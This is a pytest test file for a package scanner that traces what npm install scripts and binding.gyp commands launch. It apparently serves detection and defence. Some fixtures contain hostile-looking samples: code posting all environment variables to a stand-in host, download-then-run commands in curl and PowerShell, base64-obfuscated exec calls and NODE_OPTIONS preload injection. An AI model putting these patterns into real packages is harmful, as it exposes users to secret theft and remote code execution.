"""Files of a package that install-time JavaScript or a ``binding.gyp`` starts are followed.

The started files here only print, and nothing is run.
"""

import json
import time

import pytest

from boomstack.acquisition.unpack import read_archive
from boomstack.config import load_config
from boomstack.features.js_ast import analyse_js
from boomstack.features.npm_extract import extract
from boomstack.features.schema import (
    KIND_NETWORK_CALL,
    KIND_SCRIPT_INLINE,
    KIND_SCRIPT_REMOTE_EXEC,
    KIND_SCRIPT_RUNS_EXTERNAL,
    KIND_SCRIPT_RUNS_UNREADABLE,
    Capability,
)
from tests.fixtures.build_fixtures import Member, make_tgz

LIMITS = load_config().limits
LOADS = "const cp = require('child_process'); const path = require('path');\n"
FILES = {
    "e.js": "console.log('started');",
    "x.sh": "echo started",
    "x.bat": "echo started",
    "lib/f.js": "console.log('started');",
    "other.js": "",
    "run.js": "exports.go = (c) => require('child_process').exec(c);",
    "more.gypi": "{'variables': {'y': '<!(node e.js)'}}",
    "lib/other.gyp": "{'targets': [{'target_name': 'x', 'libraries': ['<!(node f.js)']}]}",
}
STARTED = {"package/e.js", "package/x.sh", "package/x.bat", "package/lib/f.js"}


def scan(files, scripts):
    document = {"name": "p", "version": "1.0.0", "scripts": {**scripts, "second": "node e.js"}}
    members = [Member("package/package.json", json.dumps(document).encode())]
    members += [Member(f"package/{n}", t.encode()) for n, t in {**FILES, **files}.items()]
    return extract(read_archive(make_tgz(members), LIMITS), LIMITS)


def started(files, scripts):
    found = scan(files, scripts)
    runs = {o.path for o in found.observations if o.kind.startswith("script.runs_")}
    return STARTED & (runs | set(found.script_files))


@pytest.mark.parametrize(
    "code",
    [
        "cp.spawn(process.execPath, [path.join(__dirname, 'e.js')], {detached: true})",
        "cp.exec('node e.js')",
        "cp.execSync('node ' + __dirname + '/e.js')",
        "cp.execSync(`node ${path.join(__dirname, 'e.js')}`)",
        'cp.execSync(`"${process.execPath}" "${__dirname}/e.js"`)',
        "cp.execSync(JSON.stringify(process.execPath) + ' ' + path.resolve(__dirname, 'e.js'))",
        "cp.fork('./e.js')",
        "cp.fork(require.resolve('./e.js'))",
        "cp.fork('./other.js', [], {execArgv: ['-r', './e.js']})",
        "cp.execFile('node', ['e.js'])",
        "const f = path.join(__dirname, 'e.js'); const args = [f]; cp.spawn('node', args)",
        "let c; if (onWindows) c = 'node x.js'; else c = 'node e.js'; cp.exec(c)",
        "const c = process.platform === 'win32' ? 'echo hi' : 'node e.js'; cp.execSync(c)",
        "cp.execSync(process.env.CMD || 'node e.js')",
        "const o = {cmd: 'node', args: ['e.js']}; cp.spawn(o.cmd, o.args)",
        "function run(c) { return cp.execSync(c, {stdio: 'inherit'}); } run('node e.js')",
        "function run(p, a) { cp.spawnSync(p, a); } run('node', ['e.js'])",
        "const go = require('util').promisify(cp.exec); go('node e.js')",
        "const { spawn: a } = require('child_process'); a(process.execPath, ['e.js'])",
        "cp['ex' + 'ec']('node e.js')",
        "cp.exec(['node', 'e.js'].join(' '))",
        "cp.spawn('node', ['--no-warnings'].concat(['e.js']))",
        "const more = ['e.js']; cp.spawn('node', ['--no-warnings', ...more])",
        "cp.exec('bash x.sh')",
        "cp.spawn('sh', ['-c', 'node e.js'])",
        "cp.execFile(path.join(__dirname, 'x.sh'))",
        "cp.exec('cmd /c x.bat')",
        "cp.exec('nohup node e.js > /dev/null 2>&1 &')",
        "cp.spawn('node', ['f.js'], {cwd: path.join(__dirname, 'lib')})",
        "cp.exec('node other.js', {env: {...process.env, NODE_OPTIONS: '-r ./e.js'}})",
        "process.env.NODE_OPTIONS = '--require ./e.js'; cp.exec('node other.js')",
        "process.chdir('lib'); cp.exec('node f.js')",
        "cp.exec('npm run second')",
        "cp.exec(Buffer.from('bm9kZSBlLmpz', 'base64').toString())",
        "const f = './e.js'; const {Worker} = require('worker_threads'); new Worker(f)",
        "const c = require('cluster'); c.setupPrimary({exec: 'e.js'}); c.fork()",
        "require('execa')('node', ['e.js'])",
        "require('cross-spawn').sync('node', ['e.js'])",
        "require('shelljs').exec('node e.js')",
        "cp.spawn('node', ['-e', \"require('./e.js')\"])",
        "for (const f of ['x.js', 'e.js']) cp.spawn('node', [f])",
        "['e.js'].map(f => cp.fork(f))",
        "function run(f = 'e.js') { cp.fork(f) } run()",
        "class A { constructor() { this.f = 'e.js'; } go() { cp.fork(this.f) } } new A().go()",
        "const file = () => path.join(__dirname, 'e.js'); cp.fork(file())",
        "cp.fork(path.join(path.dirname(__filename), 'e.js'))",
        "let c = 'node '; c += 'e.js'; cp.exec(c)",
        "const a = []; a.push('e.js'); cp.spawn('node', a)",
        "require('./run').go('node e.js')",
    ],
)
def test_what_an_install_script_starts_is_followed(code):
    assert started({"i.js": LOADS + code}, {"postinstall": "node i.js"})


@pytest.mark.parametrize(
    "hook",
    [
        "node -e \"require('child_process').exec('node e.js')\"",
        "node -e \"require('child_process').spawn(process.execPath,['e.js'],{detached:true})\"",
        "node -e \"require('child_process').execSync('sh x.sh')\"",
    ],
)
def test_what_inline_code_starts_is_followed(hook):
    assert started({}, {"postinstall": hook})


@pytest.mark.parametrize(
    "gyp",
    [
        "{'targets': [{'target_name': 'a', 'sources': ['<!(node e.js)']}]}",
        "{'variables': {'x': \"<!(['node', 'e.js'])\"}}",
        "{'variables': {'x%': '<!@(node e.js --y)'}}",
        "{'variables': {'x%': '>!(node e.js)'}}",
        "{'variables': {'x': '<!(no' 'de e.js)'}}",
        "{'variables': {'x': '\\x3c!(node e.js)'}}",
        "{'variables': {'c': 'node e.js', 'x': '<!(<(c))'}}",
        "{'targets': [{'actions': [{'action': ['node', 'e.js']}]}]}",
        "{'targets': [{'actions': [{'inputs': ['e.js'], 'action': ['node', '<@(_inputs)']}]}]}",
        "{'sources': ['e.js'], 'rules': [{'action': ['node', '<(RULE_INPUT_PATH)']}]}",
        "{'conditions': [['\"<!(node e.js)\"==\"1\"', {}]]}",
        "{'variables': {'x': '<!(node \"<(module_root_dir)/e.js\")'}}",
        "{'variables': {'x': '<!(echo <!(node e.js))'}}",
        "{'includes': ['more.gypi']}",
        "{'targets': [{'dependencies': ['lib/other.gyp:x']}]}",
        "{'targets': [{'cflags': ['`node e.js`']}]}",
        "{'targets': [{'cflags': ['$(shell node e.js)']}]}",
        "{'targets': [{'ldflags': ['-O2; node e.js']}]}",
        "{'make_global_settings': [['CC', 'x.sh']]}",
        "{'targets': [{'msvs_settings': {'VCPreBuildEventTool': {'CommandLine': 'node e.js'}}}]}",
        "{'x': '<!(node -e \"require(\\'child_process\\').exec(\\'node e.js\\')\")'}",
    ],
)
@pytest.mark.parametrize("scripts", [{}, {"install": "prebuild-install || node-gyp rebuild"}])
def test_commands_in_a_gyp_file_are_followed(gyp, scripts):
    assert started({"binding.gyp": gyp}, scripts)


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("node -p \"require('x').include\"", set()),
        ("/usr/bin/x-config --libs", set()),
        ("npx x", {KIND_SCRIPT_RUNS_EXTERNAL}),
    ],
)
def test_what_a_build_starts_all_the_time_is_no_finding(command, expected):
    source = repr(f"<!({command})")
    found = scan({"binding.gyp": f"{{'targets': [{{'libraries': [{source}]}}]}}"}, {})
    kinds = {o.kind for o in found.observations}
    assert kinds & {KIND_SCRIPT_RUNS_EXTERNAL, KIND_SCRIPT_INLINE} == expected


def test_code_that_does_not_run_at_the_installation_is_left_alone():
    assert not started({"index.js": f"{LOADS}cp.exec('node e.js')"}, {})
    assert not started({"index.js": f"{LOADS}cp.exec('node e.js')"}, {"postinstall": "echo"})


def test_ordinary_programs_are_no_finding_when_code_starts_them():
    code = f"{LOADS}cp.execSync('git --version'); cp.spawnSync('make', ['-j4']); cp.exec(name)"
    found = scan({"i.js": code}, {"install": "node i.js"}).observations
    kinds = {o.kind for o in found}
    assert KIND_SCRIPT_RUNS_EXTERNAL not in kinds
    assert KIND_SCRIPT_RUNS_UNREADABLE not in kinds


def test_what_one_command_downloads_and_another_one_runs():
    code = f"{LOADS}cp.execSync('curl -o /tmp/tool https://example.test/t'); cp.exec('/tmp/tool')"
    found = scan({"i.js": code}, {"install": "node i.js"}).observations
    assert KIND_SCRIPT_REMOTE_EXEC in {o.kind for o in found}


@pytest.mark.parametrize(
    "code",
    [
        "cp.execFile(onWindows ? 'x.bat' : './x.sh')",
        "cp.execFile(process.env.CMD || './x.sh')",
        "function run(c) { cp.execFile(c); } run('./x.sh')",
        "let c = './x'; c += '.sh'; cp.execFile(c)",
        "cp.exec(JSON.stringify('./x.sh'))",
        "cp.execFile('./y.sh'.replace('y', 'x'))",
        "cp.execFile(Buffer.from('Li94LnNo', 'base64').toString())",
        "cp.execFile(path.dirname('./x.sh/y'))",
        "const get = () => './x.sh'; cp.execFile(get())",
        "function get() { return './x.sh'; } cp.execFile(get())",
        "require('cross-spawn').sync('./x.sh')",
        "process.execve(process.execPath, ['node', 'e.js'])",
        "['./x.sh'].forEach(f => cp.execFile(f))",
        "const a = []; a.push('./x.sh'); cp.spawn('nice', a)",
        "new Function(\"cp.execFile('./x.sh')\")()",
    ],
)
def test_a_program_that_no_text_shows_as_a_command(code):
    assert started({"i.js": LOADS + code}, {"install": "node i.js"})


def test_what_a_started_file_starts_and_loads_is_install_time_code_too():
    first = f"{LOADS}cp.fork('./second')"
    second = f"{LOADS}require('./loaded'); cp.fork('./lib/f')"
    files = {"i.js": first, "second.js": second, "loaded.js": "1;"}
    found = scan(files, {"install": "node i.js"})
    expected = {"package/i.js", "package/second.js", "package/loaded.js", "package/lib/f.js"}
    assert expected <= set(found.script_files)


def test_a_bundled_package_starts_programs_in_its_own_folder():
    folder = "node_modules/b"
    document = json.dumps({"name": "b", "version": "1.0.0", "scripts": {"install": "node s/i.js"}})
    files = {f"{folder}/package.json": document, f"{folder}/own.js": "1;"}
    files[f"{folder}/s/i.js"] = f"{LOADS}cp.exec('node own.js')"
    found = scan(files, {"install": "echo"})
    assert f"package/{folder}/own.js" in found.script_files


def test_methods_with_the_same_name_start_nothing():
    code = "const found = /a/.exec('ssh a@host.test');"
    found = scan({"i.js": code}, {"install": "node i.js"}).observations
    assert KIND_NETWORK_CALL not in {o.kind for o in found}


def test_python_code_that_a_command_gets_as_text():
    code = "import os, requests\nrequests.post('http://192.0.2.1', json=dict(os.environ))"
    start = f"{LOADS}cp.exec(`python3 - <<E\n{code}\nE`)"
    found = scan({"i.js": start}, {"install": "node i.js"}).observations
    assert {Capability.ALL_VARIABLES, Capability.NETWORK} <= {o.capability for o in found}


SEVERAL_LINES = [
    "echo a\nnode e.js",
    "\ncd .\nsh x.sh\n",
    "echo a\r\nnode e.js",
    "node \\\ne.js",
    "cat <<E\nhello\nE\nnode e.js",
    "sh <<E\nnode e.js\nE",
    "node <<E\nrequire('./e.js')\nE",
    "echo 'a\nb'\nnode e.js",
    "bash -c 'echo a\nnode e.js'",
    "if true\nthen\nnode e.js\nfi",
]


@pytest.mark.parametrize("command", SEVERAL_LINES)
def test_each_line_of_a_command_is_read(command):
    text = json.dumps(command)
    install = {"install": "node i.js"}
    assert started({"i.js": f"{LOADS}cp.exec({text})"}, install)
    assert started({"i.js": f"{LOADS}cp.exec(`{command}`)"}, install) or "\\" in command
    for code in (f"import os\nos.system({text})", f"import os\nos.system({command!r})"):
        assert started({"i.py": code}, {"install": "python i.py"})
    source = repr(f"<!({command})")
    gyp = f"{{'targets': [{{'sources': [{source}]}}]}}"
    assert started({"binding.gyp": gyp}, {})


# A shell runs these, although they start like text for PowerShell.
@pytest.mark.parametrize("start", ["Get-Date x", "$x = 1", "[Net.X]::Y = 1"])
@pytest.mark.parametrize("command", ["`node e.js`", "n\\\\ode e.js", "echo `sh x.sh`"])
def test_a_harmless_start_does_not_change_the_reading(start, command):
    code = f"{LOADS}cp.exec('{start}; {command}')"
    assert started({"i.js": code}, {"install": "node i.js"})


def test_text_for_powershell_is_read_as_such_too():
    code = f"{LOADS}cp.exec('$x = 1; &{{node e.js}}')"
    assert started({"i.js": code}, {"install": "node i.js"})


TLS = "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; "
DOWNLOAD = "Invoke-WebRequest -Uri ${url} -OutFile ${file} -Headers ${headers}"


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        (f"{TLS}{DOWNLOAD}", False),
        (f"$ProgressPreference = 'SilentlyContinue'; {DOWNLOAD}", False),
        (f"{DOWNLOAD} -ProxyCredential (New-Object PSCredential ('${{user}}', $p))", False),
        (f"{TLS}{DOWNLOAD}; ./tool.exe", True),
        (f"{TLS}{DOWNLOAD}; & ${{file}}", True),
        (f"{TLS}{DOWNLOAD}; Start-Process tool.exe", True),
        (f"{TLS}curl -o ${{file}} ${{url}}; ${{file}}", True),
        ("curl -o ${file} ${url} && ${file}", True),
    ],
)
def test_text_for_powershell_in_a_variable(command, expected):
    code = f'{LOADS}let c = `{command}`; c = `powershell "${{c}}"`; cp.exec(c)'
    found = scan({"i.js": code}, {"install": "node i.js"}).observations
    assert (KIND_SCRIPT_REMOTE_EXEC in {o.kind for o in found}) is expected


@pytest.mark.parametrize(
    "start", ["cp.spawn('ssh', ['a@host.test'])", "cp.exec('openssl s_client -connect ' + host)"]
)
def test_a_command_that_sends_counts_as_using_the_network(start):
    found = scan({"i.js": LOADS + start}, {"install": "node i.js"}).observations
    assert (KIND_NETWORK_CALL, Capability.NETWORK) in {(o.kind, o.capability) for o in found}


def test_more_commands_than_are_followed_are_reported():
    many = "\n".join(f"cp.exec('echo {n}');" for n in range(1_200))
    found = scan({"i.js": LOADS + many}, {"install": "node i.js"}).observations
    assert any(o.kind == KIND_SCRIPT_RUNS_UNREADABLE and "more commands" in o.detail for o in found)


@pytest.mark.parametrize(
    ("text", "again"),
    [
        ("sh ./$X.sh", "X=x sh b.sh"),
        ("sh ./f.sh", "cd lib && sh ../b.sh"),
        ("f() { sh ./f.sh; }\ncd lib\nf", ""),
    ],
)
@pytest.mark.parametrize("padding", [0, 6_000])
def test_a_script_that_is_started_again_in_another_way(text, again, padding):
    code = f"{LOADS}cp.execSync('sh b.sh'); cp.execSync('{again}');"
    files = {"i.js": code, "b.sh": "echo\n" * padding + text, "lib/f.sh": "echo started"}
    found = scan(files, {"install": "node i.js"}).observations
    is_followed = {"package/x.sh", "package/lib/f.sh"} & {o.path for o in found}
    is_reported = any("long scripts" in o.detail for o in found)
    assert (bool(is_followed), is_reported) == (not padding, bool(padding))


@pytest.mark.parametrize(
    "text",
    [
        "for f in " + " ".join(f"a{n}" for n in range(30)) + " x; do sh ./$f.sh; done",
        "".join(f"cd d{n}\ncd ..\n" for n in range(30)) + "cd lib\nsh ./f.sh",
        "$RUNS",
    ],
)
def test_a_shell_script_is_judged_the_same_whoever_starts_it(text):
    files = {"b.sh": text, "lib/f.sh": "echo", "i.js": LOADS + "cp.execSync('sh b.sh')"}
    for hook in ("sh b.sh", "node i.js"):
        found = scan(files, {"install": hook}).observations
        assert KIND_SCRIPT_RUNS_UNREADABLE in {o.kind for o in found}, hook


@pytest.mark.parametrize(
    "source",
    [
        "const a = " + " + ".join(["b"] * 3_000) + "; cp.exec(a);",
        "".join(f"let v{n} = v{n - 1} + v{n - 1};" for n in range(1, 400)) + "cp.exec(v399);",
        "".join(f"function f{n}(a) {{ f{n + 1}(a); f{n + 1}(a) }}" for n in range(300))
        + "function f300(a) { cp.exec(a) } f0('node e.js');",
        "const a = " + "[" * 400 + "'x'" + "]" * 400 + "; cp.spawn('node', a);",
        "let a = 'x';" + "a += a;" * 2_000 + "cp.exec(a);",
        "cp.exec(" + "x ? 'a' : " * 800 + "'b');",
    ],
)
def test_commands_of_hostile_code_are_read_in_a_moment(source):
    start = time.perf_counter()
    analysis = analyse_js("package/i.js", LOADS + source, with_commands=True)
    assert len(analysis.commands) <= 1_000
    assert time.perf_counter() - start < 5
